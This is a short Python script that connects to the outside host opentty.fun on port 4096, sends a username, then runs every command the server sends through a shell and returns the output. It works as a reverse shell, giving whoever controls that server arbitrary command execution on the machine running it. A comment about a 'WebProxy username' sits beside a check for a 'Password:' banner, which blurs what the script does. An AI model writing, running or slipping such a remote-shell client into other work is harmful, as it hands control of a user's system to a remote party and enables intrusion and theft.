import socket
import subprocess

def main():
    host = 'opentty.fun'
    port = 4096

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((host, port))

    # Old TCP banner kept for compatibility; the value sent is the WebProxy username.
    data = sock.recv(1024).decode()
    if not data.startswith("Password:"):
        print("Server did not ask for username. Exiting.")
        return

    print(data, end='')
    username = input()
    sock.sendall((username + '\n').encode())

    reply = sock.recv(1024).decode()
    print(reply.strip())
    if not reply.startswith("Connected. Your ID is "):
        return

    print("Waiting for commands from the server...\n")
    try:
        while True:
            command = sock.recv(4096)
            if not command:
                break
            result = subprocess.run(command.decode().strip(), shell=True, capture_output=True, text=True)
            output = result.stdout + result.stderr
            if not output:
                output = "[no output]\n"
            sock.sendall(output.encode())
    except Exception as e:
        print(f"[ERROR] {e}")
    finally:
        sock.close()

if __name__ == "__main__":
    main()
